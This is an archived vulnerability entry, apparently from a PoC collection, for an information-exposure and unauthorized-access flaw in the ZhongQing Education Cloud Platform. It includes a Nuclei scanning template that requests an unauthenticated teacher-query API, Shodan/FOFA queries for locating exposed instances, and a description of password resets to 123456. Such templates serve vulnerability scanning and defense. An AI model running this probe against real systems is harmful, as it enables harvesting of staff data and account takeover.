---
title: 'zqnb-educationcloud-exposure: ZhongQing Education Cloud Platform - Information Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ZhongQing Education Cloud Platform
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zqnb-educationcloud-exposure.yaml
biupoc_url: https://poc.biu.life/ti/agfW1gX-aqqY0FqmxY9F2zsirzD_H-bzN9xFzThKG25Civa2aXQUuvmVpTUgWiajR64Pwy-m482uwgB73xs2wQqX2mzd7BsI1U5DvdpZZLkzpwMGJnN19s-yog
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zqnb-educationcloud-exposure.yaml
- https://cve.imfht.com/poc_detail/0c71400153242742b04851b6289ae9c2ce0700a7?lang=en
- https://cve.imfht.com/poc_detail/0c71400153242742b04851b6289ae9c2ce0700a7
- https://pentest-tools.com/vulnerabilities-exploits/zhongqing-education-cloud-platform-information-exposure_29165
- https://s4e.io/tools/zhongqing-education-cloud-platform-information-exposure-scanner
---

# zqnb-educationcloud-exposure: ZhongQing Education Cloud Platform - Information Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/agfW1gX-aqqY0FqmxY9F2zsirzD_H-bzN9xFzThKG25Civa2aXQUuvmVpTUgWiajR64Pwy-m482uwgB73xs2wQqX2mzd7BsI1U5DvdpZZLkzpwMGJnN19s-yog) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ZhongQing Education Cloud Platform
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Zhongqing Naboo Education Cloud Platform is a deep application supporting teaching and research. Information leakage and unauthorized access exist in the cloud platform system. The password can be reset to 123456 through the leaked user name. The application system does not effectively verify identity on some function pages, allowing direct access and operation on sensitive endpoints. This may enable attackers to obtain sensitive information or reset credentials without proper authorization.

## PoC

```yaml
id: zqnb-educationcloud-exposure

info:
  name: ZhongQing Education Cloud Platform - Information Exposure
  author: ritikchaddha
  severity: high
  description: |
    Zhongqing Naboo Education Cloud Platform is a deep application supporting teaching and research. Information leakage and unauthorized access exist in the cloud platform system. The password can be reset to 123456 through the leaked user name. The application system does not effectively verify identity on some function pages, allowing direct access and operation on sensitive endpoints. This may enable attackers to obtain sensitive information or reset credentials without proper authorization.
  impact: |
    Information leakage allows attackers to obtain sensitive data such as usernames. With leaked information, attackers are able to reset passwords and further compromise the system, causing privacy breaches, unauthorized access, or malicious damage to the application system.
  reference:
    - https://www.pwnwiki.org/index.php?title=%E4%B8%AD%E6%85%B6%E7%B4%8D%E5%8D%9A%E6%95%99%E8%82%B2%E9%9B%B2%E5%B9%B3%E8%87%BA%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%26%E6%9C%AA%E6%8E%88%E6%AC%8A%E8%A8%AA%E5%95%8F%E6%BC%8F%E6%B4%9E
  classification:
    cwe-id: CWE-284
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-1474228802
    fofa-query: icon_hash="-1474228802"
  tags: exposure,zqnb,education,cloud

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/TeacherQuery/SearchTeacherInSiteWithPagerRecords"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'LoginName'
          - 'UserAvatar'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 490a004630440220622963c5938e7927d2d7638f109c8552ba9c53e89e47c0fad43b0e150f348cc402203f31843f4c2ac97475f07c080b3c52486461d53d0c8324977b55fa0418d086e9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_zqnb-educationcloud-exposure-zhongqing-education-cloud-platform-information-exposure.yaml`](../../pocs/2026/2026_zqnb-educationcloud-exposure-zhongqing-education-cloud-platform-information-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zqnb-educationcloud-exposure.yaml
- https://cve.imfht.com/poc_detail/0c71400153242742b04851b6289ae9c2ce0700a7?lang=en
- https://cve.imfht.com/poc_detail/0c71400153242742b04851b6289ae9c2ce0700a7
- https://pentest-tools.com/vulnerabilities-exploits/zhongqing-education-cloud-platform-information-exposure_29165
- https://s4e.io/tools/zhongqing-education-cloud-platform-information-exposure-scanner
